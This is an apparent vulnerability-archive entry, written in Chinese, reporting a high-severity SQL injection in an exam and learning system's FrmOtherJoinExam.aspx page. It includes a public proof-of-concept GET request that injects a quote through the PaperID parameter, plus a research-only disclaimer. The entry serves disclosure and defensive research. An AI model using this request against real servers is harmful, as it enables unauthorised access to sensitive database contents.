---
title: 考试学习系统 FrmOtherJoinExam.aspx SQL注入
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 考试学习系统
published: '2025-08-20'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9956.html
biupoc_url: https://poc.biu.life/ti/lU9I6b-Kjt7QiKf-hYPY66CC61j66cQOBpz86yimfTZ0gapqE56Z14238L-sCGKyjOCY5YpbGCA82bCr8JkrxbujZaEgnuZg_AnsbD0
references:
- https://www.ddpoc.com/DVB-2025-9956.html
---

# 考试学习系统 FrmOtherJoinExam.aspx SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lU9I6b-Kjt7QiKf-hYPY66CC61j66cQOBpz86yimfTZ0gapqE56Z14238L-sCGKyjOCY5YpbGCA82bCr8JkrxbujZaEgnuZg_AnsbD0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：考试学习系统
- **收录日期**：2025-08-20
- **PoC 状态**：Public

## 描述

考试学习系统 FrmOtherJoinExam.aspx 存在SQL注入漏洞，攻击者可利用此漏洞获取数据库敏感信息。

## PoC

```http
GET /FrmOtherJoinExam.aspx?UserCode=123456&PaperID=12'&PaperName=2&Flag=1 HTTP/1.1
Host:
```

独立文件：[`pocs/2025/2025_考试学习系统-frmotherjoinexam-aspx-sql注入.http`](../../pocs/2025/2025_考试学习系统-frmotherjoinexam-aspx-sql注入.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-9956.html
